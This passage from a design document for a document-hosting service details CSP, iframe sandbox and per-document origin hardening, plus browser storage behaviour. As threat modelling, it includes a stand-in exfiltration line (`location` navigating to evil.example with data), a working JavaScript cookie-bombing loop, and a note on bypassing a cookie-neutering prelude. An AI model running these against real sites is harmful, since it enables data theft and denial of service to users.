  with exact `frame-src https://<docid>.slopcafe.tech`).
- **Homepage `/` (`serveHomepage`, `HOMEPAGE_PUBLIC_ID`):** always public,
  embeds tokenless `https://<homepageDocId>.slopcafe.tech/d/${homepageId}/raw`
  with exact `frame-src https://<homepageDocId>.slopcafe.tech`.
- **Historical version `/d/:id/v/:n` (`serveVersionShell`):** operator-only;
  always mints a `"version"` token (for both public and private docs) and embeds
  `https://<docid>.slopcafe.tech/d/:id/v/:n/raw?t=<token>`. For scripted
  versions, `/d/:id/v/:n` omits `allow-same-origin` by default (`sandbox="allow-scripts"`)
  so unpromoted drafts cannot mutate the operator's live saved storage (§10.1).

Single-domain mode collapses all four shells back to today's same-origin `/raw`.

## 8. The two-sided CSP handshake, scripted `RAW_CSP` & top-level CSP `sandbox`

Cross-origin embedding requires *both* origins to opt in, so two CSP builders
in `src/serve-policy.ts` move together in multi-origin mode (staying
byte-identical to today's static strings when `CONTENT_ORIGIN` is unset):

- **Shell page (app origin, `SHELL_CSP`):**
  Today's verbatim policy is:
  ```
  default-src 'none'; script-src 'self'; style-src 'unsafe-inline';
  frame-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'
  ```
  In multi-origin mode, because every shell handler already knows the exact
  `public_id` before sending headers, `frame-src 'self'` becomes the **exact**
  per-document origin **`frame-src https://<docid>.slopcafe.tech`** (strictly
  tighter than wildcard `frame-src https://*.slopcafe.tech`: a shell can only
  ever frame its own document's origin). **Load-bearing security role:**
  `sandbox` never stops a browsing context from navigating *itself* (`location
  = "https://evil.example/?d=…"`), and CSP `navigate-to` was removed from W3C
  CSP3 with zero browser support. Inside the shell, `SHELL_CSP`'s exact
  `frame-src` is the **load-bearing wall** that blocks a framed scripted
  document from navigating to any off-origin URL (preventing self-navigation
  exfiltration and phishing). `script-src 'self'` (for `/shell.js`, which has
  **no** `message` event listener — pinned as a regression invariant) and every
  other directive stay untouched.
- **Content `/raw` (per-document origin, `RAW_CSP`):**
  Today's verbatim static policy is:
  ```
  default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline' data:;
  font-src 'self' data:; frame-ancestors 'self'; base-uri 'none'; form-action 'none'
  ```
  In multi-origin mode, `frame-ancestors 'self'` becomes
  `frame-ancestors https://slopcafe.com` (built from `APP_ORIGIN`, exact, no
  wildcard), **and every content-origin `/raw` response still carries an HTTP
  CSP `sandbox` directive** — updated cleanly for per-document origins:
  - **Static versions on `<docid>.slopcafe.tech`:** emit
    `sandbox allow-popups allow-popups-to-escape-sandbox` (no `allow-scripts`,
    no `allow-same-origin`), matching the shell's static iframe `SANDBOX` so
    clicked `target="_blank"` links open tabs while forcing an opaque origin
    (`null`) with zero script execution both framed and at top level.
  - **Scripted versions on `<docid>.slopcafe.tech`:** emit
    **`sandbox allow-scripts allow-same-origin`** on live `/d/:id/raw` (no
    `allow-popups*`, no `allow-modals`, no `allow-forms`, no
    `allow-top-navigation*`, no `allow-downloads`), and opaque **`sandbox
    allow-scripts`** (without `allow-same-origin`) by default on draft/historical
    previews `/d/:id/v/:n/raw` (§10.1).
  - **App-origin Bearer `/raw`, `/d/:id`, and `/s/:slug` in multi-origin mode:**
    keep static `RAW_CSP` (never adding `script-src`) **and add bare `sandbox`**
    (opaque origin, zero flags) as defense-in-depth in case a scripted doc's `H`
    fetched over Bearer is ever rendered directly in a browser or webview (§11.2).
- **What HTTP CSP `sandbox` protects at top level — and what it CANNOT protect:**
  1. **Why omitting `allow-same-origin` from the HTTP header would break
     storage:** A document's effective sandbox is the *intersection of
     permissions* across the `<iframe sandbox="…">` attribute and the HTTP
     `Content-Security-Policy: sandbox …` header. Leaving Round 2's bare
     `sandbox allow-scripts` in the HTTP header would force an opaque origin
     (`null`) even when the iframe sets `allow-same-origin`, breaking
     `localStorage` and `IndexedDB` completely (conversely, a stale static shell
     plus a newly promoted scripted version fails safe to static via the same
     intersection rule).
  2. **What HTTP CSP `sandbox` protects top-level:** `frame-ancestors` governs
     framing only and does not stop a user from navigating directly to
     `https://<docid>.slopcafe.tech/d/:id/raw`. Under per-document origins, the
     unique subdomain `<docid>.slopcafe.tech` isolates Document A from Document B
     at top level, while HTTP CSP `sandbox allow-scripts allow-same-origin`
     still blocks `window.open()` popups, `alert()`/`confirm()`/`prompt()`
     modals, HTML `<form>` submissions, and automatic downloads.
  3. **What HTTP CSP `sandbox` CANNOT protect top-level (self-navigation):**
     HTML `sandbox` **always allows a browsing context to navigate itself**
     (`location.href = "https://evil.example/?d=…"`, `location.replace(…)`,
     `<meta http-equiv="refresh">`), and CSP **`navigate-to` was removed from
     W3C CSP3 and has zero browser support** (Chrome, Firefox, and Safari all
     ignore it). When framed inside `slopcafe.com`, `SHELL_CSP`'s exact
     `frame-src https://<docid>.slopcafe.tech` blocks off-origin self-navigation;
     **at top level, nothing does** — a scripted doc opened standalone can
     exfiltrate its content, typed input, `localStorage`, and `?t=` token in one
     line and land the tab on a phishing page. That is why **Decision #2
     recommends enforcing framed-only for private scripted docs** (via
     `Sec-Fetch-Dest: iframe`) and allowing standalone top-level access for
     public scripted docs only (with the honest Safari trade-off documented in
     §10 and §14).
- **Scripted `RAW_CSP` directives (derived from the served version's profile):**
  Under `default-src 'none'` with no `script-src`, browsers block all script
  execution even when `allow-scripts` is set. For **scripted versions only**
  (when rung 3 is on and the served version's profile is scripted), `RAW_CSP`:
  - adds `script-src` matching Kyle's decision on inline/module/eval scripts
    (the baseline self-contained choice is `script-src 'unsafe-inline'`, keeping
    external script hosts blocked; **never** add `'self'` to a scripted
    `script-src`, and keep `'unsafe-eval'` / `wasm-unsafe-eval` / external CDNs
    off unless explicitly chosen);
  - **explicitly emits `worker-src 'none'; child-src 'none'; frame-src 'none';
    object-src 'none'; manifest-src 'none'`** (emitted on *all* content `/raw`
    responses, static and scripted). **Why explicit denial is mandatory:** per
    W3C CSP3, `worker-src` falls back to `child-src`, then **`script-src`**,
    then `default-src`. Without explicit `worker-src 'none'` and `child-src
    'none'`, setting `script-src` silently hands worker governance to
    `script-src` — not `default-src` — so adding `'self'`, `blob:`, or a CDN
    under Decision #5 would silently allow Web Workers and Service Workers (and
    a registered Service Worker on `<docid>.slopcafe.tech` would outlive revoke
    and intercept every future `?t=` token!). Belt-and-suspenders at the HTTP
    layer: content hosts **never** serve a JavaScript MIME type (`text/html;
    charset=utf-8` + `nosniff` only) and return opaque `404` for any request
    carrying a `Service-Worker` header (§4.2);
  - adds explicit `connect-src 'none'` (blocking `fetch()`, `XMLHttpRequest`,
    `WebSocket`, `EventSource`, and `navigator.sendBeacon()` — **not** total
    exfiltration; see §14 for residual channels) — or Kyle's chosen network
    policy;
  - adds `webrtc 'block'` where supported (blocking WebRTC ICE/STUN/DNS
    exfiltration in supporting engines; residual risk on non-supporting engines
    is tracked in §14);
  - **drops `'self'` from `img-src` and `font-src`** (`img-src data:; font-src
    data:`) so scripted versions cannot issue subresource requests back to
    `<docid>.slopcafe.tech`;
  - sets `sandbox allow-scripts allow-same-origin` on live scripted `/raw`
    (no `allow-popups*` in v1) and `sandbox allow-scripts` (no
    `allow-same-origin`) by default on `/d/:id/v/:n/raw`.
  Static versions **never** receive `script-src` or `allow-same-origin` even in
  multi-origin mode.
- **Additional hardening headers on every content `/raw` response:**
  Alongside `COMMON_HEADERS` (`Cache-Control: no-store`, `Referrer-Policy:
  no-referrer`, `X-Content-Type-Options: nosniff`, `X-Robots-Tag: noindex`),
  every content-origin `/raw` response emits:
  - `Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=(), bluetooth=(), display-capture=(), publickey-credentials-get=(), browsing-topics=()`
    (deny-all — prevents a top-level or framed scripted doc from prompting for
    camera, microphone, geolocation, or hardware APIs);
  - `Origin-Agent-Cluster: ?1` (hints process/agent-cluster isolation per
    `<docid>.slopcafe.tech` origin rather than sharing across `*.slopcafe.tech`);
  - `Cross-Origin-Resource-Policy: same-origin` (blocks cross-origin subresource
    embedding of `/raw` responses);
  - `X-DNS-Prefetch-Control: off` (belt-and-suspenders against `<link
    rel="dns-prefetch">` DNS exfiltration, §14).
- **App-origin HTML `Cross-Origin-Opener-Policy`:**
  Send `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML pages
  (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`, and the
  document shells) as defense-in-depth isolating browsing context groups from
  any cross-origin window.
- **Subresource `'self'` note:** on static versions, `img-src 'self' data:` and
  `font-src 'self' data:` already carry `data:` (and `style-src 'unsafe-inline'
  data:` supports `<style>` blocks since sanitizer v1.4,
  [`style-support-design.md`](style-support-design.md)). On scripted versions,
  `'self'` is dropped (`img-src data:; font-src data:`). If the proposed curated
  font library ([`font-support-design.md`](font-support-design.md)) later ships
  `/fonts/*`, those static font routes would either also be exposed on the
  content origins (or a dedicated static origin) and explicitly allowlisted in
  `font-src`.

`COMMON_HEADERS` (`Cache-Control: no-store`, `Referrer-Policy: no-referrer`,
`X-Content-Type-Options: nosniff`, `X-Robots-Tag: noindex`) remain on every
`/raw` response so `?t=` tokens never leak via `Referer` and revocations take
effect immediately. In single-domain mode both framing directives collapse back
to `'self'` and nothing changes.

## 9. The JS-support gate (sandbox flags & per-version profile)

Today's static `SANDBOX` (`src/serve-policy.ts`) is:

```ts
export const SANDBOX = "allow-popups allow-popups-to-escape-sandbox";
```

Static versions keep this exact sandbox even on `<docid>.slopcafe.tech`: no
`allow-scripts`, no `allow-same-origin`, no `allow-top-navigation*`.

When scripts are enabled for a served version (rung 3 on, served version's
`script_profile === "scripted"`):

- **Use `sandbox="allow-scripts allow-same-origin"` — enforced in BOTH the
  iframe attribute AND the response HTTP CSP `sandbox` directive.**
  **Why combining `allow-scripts` + `allow-same-origin` is safe here (and ONLY
  here):**
  Standard browser security advice warns *"never combine `allow-scripts` and
  `allow-same-origin` — the embedded document can remove its own `sandbox`
  attribute."* That warning is specifically about **same-origin embedding**
  (where the iframe and its parent shell share an origin): removing the
  `sandbox` attribute on the `<iframe>` DOM element requires reaching
  `window.frameElement` or `window.parent.document`, which the browser's
  Same-Origin Policy allows **only** when iframe and parent are same-origin.
  Under Slopcafe's per-document origin architecture, **three invariants hold
  simultaneously**:
  1. **Cross-site from the embedder (`slopcafe.com`):** The iframe origin is
     `https://<docid>.slopcafe.tech` and the parent shell is
     `https://slopcafe.com`. Because they are cross-origin (and distinct
     registrable domains), `window.frameElement` returns `null` and
     `window.parent.document` throws `SecurityError`. The scripted document
     **cannot** access the shell DOM or strip its own `sandbox` attribute.
  2. **Unique to this single document:** `<docid>` is a lossless encoding of
     this document's 128-bit `public_id`, and `withContentOrigin` +
     `contentHandler` refuse to serve any other document on this host
     (`id === hostPublicId`). No other document shares its origin, DOM,
     `localStorage`, or `IndexedDB`.
  3. **Holds zero app credentials:** `awh_session` and `awh_csrf` are host-only
     cookies on `slopcafe.com` and structurally cannot cross to
     `*.slopcafe.tech`. There are no ambient operator or agent credentials on
     the document's origin.
  *Corollary:* **`allow-scripts allow-same-origin` must NEVER be emitted in
  single-domain mode** (where the iframe would be same-origin with
  `slopcafe.com` — the config ladder in §5 makes rung 3 impossible without
  `CONTENT_ORIGIN` set and verified distinct from `APP_ORIGIN`).
- **Still NO popups in v1 (and no modals, forms, or top-navigation):**
  `src/serve-policy.ts` justifies `allow-popups allow-popups-to-escape-sandbox`
  on static frames on the ground that *"no `allow-scripts` ⇒ no programmatic
  `window.open`; the ONLY way to spawn a popup is a real user click on an
  anchor."* That justification breaks the moment `allow-scripts` turns on:
  `rel="noopener noreferrer"` is injected by the sanitizer on `<a>` anchors
  **only** (`sanitizer/src/lib.rs`), **not** on a script's `window.open()`.
  Under `allow-scripts allow-popups allow-popups-to-escape-sandbox`, a script's
  `window.open()` retains a `WindowProxy` handle to the unsandboxed popup and
  can re-navigate it later, or exfiltrate typed `<input>` values in a popup URL
  on the next click. Therefore, in v1, scripted frames get
  **`sandbox="allow-scripts allow-same-origin"` only** — omitting:
  - `allow-popups` and `allow-popups-to-escape-sandbox` (no `window.open()` or
    popup tabs),
  - `allow-top-navigation` / `allow-top-navigation-by-user-activation` (cannot
    hijack the `slopcafe.com` shell),
  - `allow-modals` (no `alert`/`confirm`/`prompt` DoS),
  - `allow-forms` (blocks HTML `<form>` submission navigation, belt-and-suspenders
    with `form-action 'none'` — **note:** client-side interactive tools like a
    damage calculator using `<input>`, `<select>`, `<textarea>`, `<button>`, and
    `addEventListener` do **not** need `allow-forms`),
  - `allow-downloads`, `allow-pointer-lock`, `allow-orientation-lock`,
    `allow-presentation`.
  Paired with a visible **"Scripted document" marker** in the shell chrome
  (`src/serve-shell.ts`) and `Cross-Origin-Opener-Policy: same-origin` on
  app-origin HTML (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`,
  shells).
  **UX consequence (Decision #6):** Because scripted frames omit `allow-popups`
  *and* `SHELL_CSP`'s exact `frame-src https://<docid>.slopcafe.tech` blocks
  in-frame navigation to any other origin (including `/s/*` redirects back to
  `slopcafe.com`), **scripted documents have no working clickable links at all
  in v1** (neither outbound links nor cross-document links). Self-contained
  interactive tools can display copyable text/URLs instead.
- **Per-version script profile (recommended over per-document).** Because `H`
  is sanitized at **write time per version** (`src/document-write.ts`), storing
  a mutable `documents.allow_scripts` boolean breaks down: flipping the flag
  after a write does nothing useful (stored `H` was already stripped off→on, or
  remains script-bearing on→off), `published_ver` and `current_ver` can differ
  in profile, and both `POST /admin/restore` (`src/backup.ts`) and the
  identical-write no-op collapse (`updateDocumentCore`) key on the write-time
  sanitize step. Instead:
  - Record the profile on **`versions`** (e.g., `versions.script_profile TEXT
    NOT NULL DEFAULT 'static' CHECK (script_profile IN ('static', 'scripted'))`,
    paralleling `versions.source_format` from migration `0003`).
  - Derive the iframe `sandbox` attribute and `RAW_CSP` (both in the shells and
    on `/raw` + `/v/:n/raw`) from the **served version's** profile
    (`v.script_profile` via `SERVED_VER_SQL` for live renders, and `version_no
    = ?` for `/v/:n`). Least privilege: static versions keep static `SANDBOX`
    and scriptless `RAW_CSP` even on `<docid>.slopcafe.tech` when rung 3 is on,
    and a historical or promoted static version stays static even if a newer
    draft is scripted.
  - Treat changing a document's profile as a **content write** (minting a new
    version re-sanitized from source `S` through the target profile).
  - Include `script_profile` in `updateDocumentCore`'s **identical-write no-op
    collapse key** (alongside `source_sha256`, `sanitizer_v`, `source_format`,
    title, description, tags, slug), so re-pushing identical source `S` under a
    different profile writes a new version rather than collapsing.
  - Who may select the scripted profile (**operator-only is a required security
    condition** while `slopcafe.tech` is off the PSL, like
    `visibility`/`promote`) is tracked under open decisions #1 and #7.
- **Authoring/sanitizer layer (issue #3):** widening the Rust/WASM sanitizer
  allowlist for scripted versions — `<script>`, interactive elements like
  `<button>`/`<input>`/`<select>`/`<textarea>`/`<canvas>`/`<dialog>`, while
  keeping `on*=` attributes stripped (recommended) — must be a separate profile
  (`sanitize_scripted`) with its **own** version stamp (e.g.,
  `ammonia-scripted-v1.0` stored in `versions.sanitizer_v`) rather than bumping
  the static `sanitizer_version()` (`ammonia-v1.8`). Keeping static `sanitize()`
  and static `sanitizer_version()` unchanged avoids triggering one spurious new
  version on every existing static document's next identical re-push.

## 10. Storage scope, browser partitioning & Safari UX

This section spells out how `localStorage` and `IndexedDB` behave on
`https://<docid>.slopcafe.tech`, because modern browsers treat third-party
iframe storage differently from first-party top-level storage — and Safari in
particular has eviction rules that shape user expectations.

### 10.1 Per-origin isolation & behavior across versions

- **Per-document storage jar:** `localStorage`, `IndexedDB`, `sessionStorage`,
  and the Cache API are scoped strictly by browser origin
  `(scheme, host, port)` = `https://<docid>.slopcafe.tech`. Document A and
  Document B cannot read, enumerate, or overwrite each other's storage.
  (Service Workers and Web Workers are blocked explicitly by `worker-src 'none';
  child-src 'none'` plus MIME-type / `Service-Worker` header rejection, §8.)
- **Shared across versions of the same document:** Because the origin derives
  from the document's **stable `public_id`** — never from `version_no` — all
  versions of the same document (v1, v2, v3, …) share the exact same origin and
  therefore the same `localStorage` and `IndexedDB`.
  - **Benefit:** When an agent or operator publishes v2 of a game damage
    calculator (fixing a formula or adding an item), the user's saved loadout in
    `localStorage` survives the update seamlessly.
  - **Authoring discipline (`try/catch` around storage access, not only
    `JSON.parse`):** Chrome profiles with third-party cookies blocked (and
    strict privacy modes in Firefox/other browsers; Chrome Incognito behavior
    must be verified on staging) throw **`SecurityError`** on `window.localStorage`
    / `indexedDB.open()` access itself inside a cross-site iframe. Authoring
    guidance (`skills/publishing.md` in PR 5) must wrap **every storage read and
    write** (`try { window.localStorage.getItem(…) } catch { … }`) with an
    in-memory fallback — not only `JSON.parse` — alongside a schema version key
    and defaults for newly added fields.
  - **Draft & historical previews (`/d/:id/v/:n`) — opaque by default:**
    Rendering an unpromoted draft at `/d/:id/v/:n` with `allow-same-origin`
    would let a buggy draft read or corrupt the live published version's
    `localStorage`/`IndexedDB` in the operator's browser. Therefore, **`/d/:id/v/:n`
    omits `allow-same-origin` by default** (`sandbox="allow-scripts"` only on
    scripted `/v/:n`, forcing an opaque origin `null` so draft previews are
    isolated from live state).
  - **Operator/user "Reset saved state" lever (`Clear-Site-Data: "storage"`):**
    If a bad published version ever writes corrupt state into a user's browser
    storage, the user (or operator) needs a clean recovery lever without wiping
    all `slopcafe.tech` data. Provide a per-document reset action (e.g., from
    the shell toolbar or `/d/:id/manage`) that hits a small endpoint on
    `https://<docid>.slopcafe.tech` returning `Clear-Site-Data: "storage"`.
    Unlike `"cookies"`, W3C `Clear-Site-Data: "storage"` is **strictly
    origin-scoped** (and partition-scoped when triggered inside the iframe),
    clearing only `<docid>.slopcafe.tech`'s `localStorage`/`IndexedDB` without
    affecting any other document.
  - **Revocation:** Revoking a document stops serving its bytes (`404`); any
    client-side state already stored in a visitor's browser remains inert in
    their local browser storage until cleared or evicted, unreachable by any
    other document.

### 10.2 Browser partitioning of third-party iframe storage

When a user opens `https://slopcafe.com/d/:id` (or `/s/:slug` or `/`), the
top-level site is `slopcafe.com` and the embedded iframe is
`https://<docid>.slopcafe.tech` — a **cross-site (third-party) iframe**.

All three major browser engines (**Chrome**, **Firefox**, **Safari**) implement
**Storage Partitioning (double-keying)**: `localStorage` and `IndexedDB` inside
a third-party iframe are keyed by `(top-level site, frame origin)`:

```
Framed in Slopcafe shell:  partition = (https://slopcafe.com,             https://<docid>.slopcafe.tech)
Opened directly top-level: partition = (https://<docid>.slopcafe.tech,    https://<docid>.slopcafe.tech)
```

Three practical consequences follow directly from partitioning:

1. **Chrome and Firefox persist framed storage reliably across visits (subject
   to 3P-cookie settings):** Because Slopcafe's shells always live on
   `https://slopcafe.com` (whether visited via `/d/:id`, `/s/:slug`, or `/`),
   returning to the document hits the exact same partition key
   `(https://slopcafe.com, https://<docid>.slopcafe.tech)`. In standard Chrome
   and Firefox profiles, partitioned `localStorage` and `IndexedDB` **persist
   across browser restarts** until the user clears site data or hits
   storage-pressure eviction. *(Caveat: Chrome with "Block third-party cookies"
   enabled throws `SecurityError` on cross-site iframe storage access; scripted
   docs must handle that gracefully with `try/catch` + in-memory fallback, §10.1.)*
2. **Framed and top-level views do NOT share storage:** Because their partition
   keys differ, state saved while viewing `https://slopcafe.com/d/:id` is
   invisible if the user later opens `https://<docid>.slopcafe.tech/d/:id/raw`
   directly at top level (and vice versa). Users should pick one mode
   consistently for a given tool.
3. **Framed state is permanently tied to `APP_ORIGIN`'s registrable site:**
   Because the outer partition key is `slopcafe.com`, changing `APP_ORIGIN` to a
   different registrable domain later (e.g., migrating `slopcafe.com` to a new
   domain) orphans all framed `localStorage`/`IndexedDB` state for every
   visitor. (Similarly, under Decision #3's keyed HMAC label, rotating
   `ORIGIN_LABEL_KEY` changes the inner origin and orphans both framed and
   standalone state.)

### 10.3 Safari (WebKit) eviction & ephemeral third-party behavior

Safari (macOS, iOS, and iPadOS — all iOS browsers use WebKit) applies two
stricter policies beyond standard partitioning:

1. **Framed (third-party) storage is ephemeral across browser restarts:**
   In WebKit, third-party iframe `localStorage` and `IndexedDB` are not only
   partitioned by top-level site — they are also treated as **ephemeral**
   (typically cleared when Safari quits / the browsing session terminates). A
   scripted tool opened framed inside `https://slopcafe.com/d/:id` on Safari can
   save and read state during the active session, **but should not be expected
   to survive quitting and relaunching Safari**.
2. **Top-level (first-party) storage has a 7-day ITP inactivity cap — scoped
   per registrable domain (`slopcafe.tech`), NOT per origin:**
   When opened directly at top level (`https://<docid>.slopcafe.tech/d/:id/raw`),
   the document is first-party and its `localStorage`/`IndexedDB` **survives
   Safari restarts** — subject to WebKit Intelligent Tracking Prevention's
   **7-day cap on script-writable storage**. Crucially, WebKit tracks ITP
   inactivity **per registrable domain (eTLD+1 = `slopcafe.tech`)**, not per
   individual `<docid>.slopcafe.tech` origin:
   - Interacting (click, tap, or keyboard input) with *any* top-level
     `*.slopcafe.tech` document resets the 7-day clock for **all** of them.
   - Conversely, going **7 days of active Safari use** without direct user
     interaction on *any* `*.slopcafe.tech` top-level page deletes all
     script-writable storage (`localStorage`, `IndexedDB`, `document.cookie`,
     caches) across `*.slopcafe.tech`.
   *(On iOS/iPadOS, sites added to the Home Screen as a PWA maintain an
   independent interaction counter exempt from tab-based ITP eviction while
   used.)*

### 10.4 Expected UX: framed (`slopcafe.com`) vs. top-level (`<docid>.slopcafe.tech`)

| Dimension | Framed in shell (`https://slopcafe.com/d/:id` or `/s/:slug`) | Top-level standalone (`https://<docid>.slopcafe.tech/d/:id/raw`) |
|---|---|---|
| **URL & chrome** | Friendly/canonical URL, shell header, "Scripted document" badge, Manage link | Unguessable subdomain URL, full viewport, no shell chrome |
| **Security posture** | `sandbox="allow-scripts allow-same-origin"` (iframe + CSP), `connect-src 'none'`, no popups, **and `SHELL_CSP` exact `frame-src` blocks self-navigation** | Same HTTP CSP `sandbox` + `connect-src 'none'`, **but NO `frame-src` — script can navigate itself anywhere (`location = …`), bypassing `connect-src 'none'`** (§8, §14) |
| **Private scripted docs (Decision #2)** | Supported (recommended as **framed-only** via `Sec-Fetch-Dest: iframe`) | **Blocked by default for private scripted docs** (recommended in Decision #2) because top-level self-navigation leaks doc content, typed input, and `?t=` |
| **Chrome / Firefox persistence** | **Persists across restarts** in `(slopcafe.com, <docid>.slopcafe.tech)` partition (requires `try/catch` for 3P-cookie-blocked Chrome) | **Persists across restarts** in first-party `<docid>.slopcafe.tech` bucket |
| **Safari persistence** | **Session/ephemeral** — may clear when Safari quits | **Persists across restarts**, subject to Safari's **7-day ITP inactivity cap (per registrable domain `slopcafe.tech`)** |
| **Storage sharing between modes** | **Separate bucket** from top-level (and permanently tied to `APP_ORIGIN` site) | **Separate bucket** from framed |
| **Private doc reload** | Seamless: reloading `slopcafe.com/d/:id` re-mints `?t=` transparently | Only reachable if Kyle chooses Decision #2's alternative (`?t=` expires after ~5 min; re-open via `slopcafe.com/d/:id`) |

**UX and authoring recommendations:**

- **Keep private scripted docs framed-only; allow standalone top-level for
  public scripted docs only (Decision #2 recommended):** Because CSP
  `navigate-to` has zero browser support and `sandbox` always allows
  self-navigation, only the shell's exact `frame-src` stops a scripted doc from
  navigating away with its content and `?t=` token. Offering "Open standalone"
  (or direct top-level `/raw`) only for **public** scripted docs preserves
  Safari first-party persistence for public tools while protecting private docs'
  content and `?t=` tokens. *(If Kyle wants Safari cross-restart persistence for
  private scripted tools, Decision #2 lays out the explicit trade-off to accept
  top-level self-navigation under operator-only gating.)*
- **Defensive storage wrapper + export/import for durable tools:** Authoring
  guidance (`skills/publishing.md` in PR 5) should instruct scripted tools to:
  (a) wrap every `localStorage`/`IndexedDB` access in `try/catch` with an
  in-memory fallback (handles Chrome with 3P cookies blocked and opaque
  `/d/:id/v/:n` previews), and (b) include a simple copy/paste JSON
  export/import control (works locally under `connect-src 'none'` with zero
  network calls, protecting against Safari's ephemeral framed storage / 7-day
  cap and user cache clears).

## 11. Boundaries & surface interactions (cookies, PSL, REST/CORS, MCP, MCP Apps)

### 11.1 Cookies (`Domain=slopcafe.tech`), cookie bombing & why PSL is NOT a fix

**App-to-content boundary (hard cross-site isolation):** `.tech` and `.com` are
both ICANN gTLDs on the Public Suffix List, so `slopcafe.tech` and `slopcafe.com`
are distinct registrable domains (cross-site). Neither `awh_session` nor
`awh_csrf` (both host-only, `SameSite=Lax`, set by `src/session.ts`) can reach
any `<docid>.slopcafe.tech` origin, and no cookie set by any document on
`*.slopcafe.tech` can ever reach `slopcafe.com`. **Operational invariant:**
never attach **Cloudflare Access** or any login/authentication product to
`slopcafe.tech` (that would set `CF_Authorization` cookies on the content
domain and destroy the cookie-free boundary).

**What parent-domain cookies CANNOT break:** Because `contentHandler` ignores
incoming `Cookie` headers, never emits `Set-Cookie`, and authorizes private /
historical reads strictly via `?t=` capability tokens, a cookie written to
`Domain=slopcafe.tech` cannot touch `slopcafe.com`, hijack sessions, or forge
capability tokens.

**The HIGH residual risk — domain-wide cookie bombing (denial of service):**
Because `slopcafe.tech` is a single registrable domain and is **not** on the
Public Suffix List, a scripted document running on `https://<docA>.slopcafe.tech`
with `allow-scripts allow-same-origin` *can* execute:

```js
for (let i = 0; i < 180; i++) {
  document.cookie = `b${i}=${"x".repeat(4000)}; Domain=slopcafe.tech; Path=/; Secure`;
}
```

Modern browsers allow up to **~180 cookies × 4,096 bytes (~720 KB)** per
registrable domain, while Cloudflare's edge enforces a **128 KB total HTTP
request header limit** (raised from the historical 32 KB total / 16 KB
per-header cap). Writing ~35–180 oversized `Domain=slopcafe.tech` cookies blows
past Cloudflare's 128 KB edge limit. Every subsequent request from that browser
to **any** `*.slopcafe.tech` host — including **static** documents if Decision
#9 moves them onto `*.slopcafe.tech` — carries that oversized `Cookie:` header
and is rejected at Cloudflare's edge (HTTP `400`/`413`/`431`) before the Worker
runs. *(Note: in a cross-site iframe, browsers that block unpartitioned
third-party cookies — Safari ITP, Firefox Total Cookie Protection, Chrome with
3P cookies blocked — restrict or partition cross-site `document.cookie` writes,
and CHIPS `Partitioned` cookies require `__Host-` host-only cookies with no
`Domain` attribute. However, in default Chrome profiles or whenever a scripted
doc is opened top-level, `Domain=slopcafe.tech` writes directly to the
unpartitioned jar and breaks every `*.slopcafe.tech` host in that browser.)*

**Why the Public Suffix List (PSL) is NOT a realistic fix for SOLO:**
Adding `slopcafe.tech` to the PSL Private section would make browsers reject
`Domain=slopcafe.tech` cookies outright, **but PSL is realistically unavailable
for a small SOLO deployment**:
- PSL Private submissions require **≥2 years remaining domain registration**
  maintained continuously alongside a permanent `_psl` DNS TXT record.
- PSL governance guidelines explicitly state that projects **not serving more
  than thousands of distinct users/subdomains are quite likely to be declined**.
- Ecosystem propagation takes weeks to months even when accepted.

Do **not** treat PSL listing as a planned escape hatch. Evaluate real
non-PSL mitigations honestly instead:

| Mitigation | What it actually does (verified against primary docs) | Honest limitation / trade-off |
|---|---|---|
| **1. Cloudflare Request Header Transform Rule (`Remove Cookie`)** | Can strip the entire `Cookie` header from incoming requests before they reach the Worker (good hygiene for logs/compute on normal requests). | **Does NOT stop >128 KB cookie bombing.** Cloudflare enforces its 128 KB edge request header size limit during initial HTTP parsing **before** the Ruleset Engine / Transform Rules / Workers run. Test exact threshold & status code on staging. |
| **2. JS prelude neutering `Document.prototype.cookie` & `window.cookieStore`** | Worker prepends a tiny inline `<script>` defining non-configurable no-op accessors on `Document.prototype.cookie` and deleting `window.cookieStore` before document HTML runs. Stops *accidental* cookie writes (e.g., an LLM reaching for `document.cookie` instead of `localStorage`). | **NOT adversarial containment.** Even under `frame-src 'none'`, a hostile script can call `document.createElement("iframe")` and append it: the synchronous initial `about:blank` document inherits `<docA>.slopcafe.tech`'s origin with a **brand-new, untouched** `contentWindow.Document.prototype.cookie` and `cookieStore`. Monkey-patching every DOM element-creation path is bypassable. |
| **3. Opportunistic `Clear-Site-Data: "cookies"` + manual recovery path** | Whenever a request reaching `contentHandler` carries a non-empty `Cookie` header (under 128 KB), return `Clear-Site-Data: "cookies"`. Per W3C Clear-Site-Data, `"cookies"` clears cookies across the **entire registrable domain `slopcafe.tech`** without touching `localStorage`/`IndexedDB` — automatically self-healing stray/sub-128 KB cookies on the very next load. | **Cannot fire once a cookie bomb exceeds 128 KB** (the edge rejects the request before the Worker runs). *(Staging check: verify whether Cloudflare Custom Error Rules + Response Header Transform Rules can attach `Clear-Site-Data: "cookies"` to edge 400/413/431 responses — likely bypassed on early parser errors, so do not rely on it.)* **Guaranteed manual fallback:** user clears cookies for `slopcafe.tech` in browser site settings (`slopcafe.com` login stays intact because the domains are separate). |
| **4. Operator-only scripted opt-in (security condition, Decision #1 & #7)** | Only operator-approved versions can ever run scripts on `*.slopcafe.tech`. Turns adversarial cookie bombing from an untrusted-author attack into a rogue/buggy operator-approved script failure. | Does not prevent a buggy or compromised operator-approved script from bombing the user's own browser, nor allow opening scripted writes to untrusted third-party authors. |
| **5. Architectural blast-radius separation (Decision #1 alternatives)** | **(a)** Keep static docs on `slopcafe.com` (or a third domain) so a `*.slopcafe.tech` cookie bomb cannot break static docs; OR **(b)** default scripted docs to opaque origin (`sandbox="allow-scripts"`, no `allow-same-origin` ⇒ `document.cookie` throws) and reserve `allow-same-origin` for an explicit `"scripted-stateful"` tier. | **(a)** Loses uniform framing, complicates static↔scripted promotion, and keeps app-origin `/raw` browser-reachable for static docs. **(b)** Adds a third script profile (`static` / `scripted` / `scripted-stateful`). |

**Additional non-DoS cookie residuals without PSL:** (a) two cooperating
scripted docs on `<docA>.slopcafe.tech` and `<docB>.slopcafe.tech` within the
same partition can pass small strings (~4 KiB per cookie) via
`Domain=slopcafe.tech` cookies; and (b) a doc that naively stores state in
`document.cookie` instead of `localStorage`/`IndexedDB` can see a sibling's
parent-domain cookie. Authoring guidance should direct scripted tools to use
`localStorage`/`IndexedDB` (strictly origin-isolated even without PSL) and
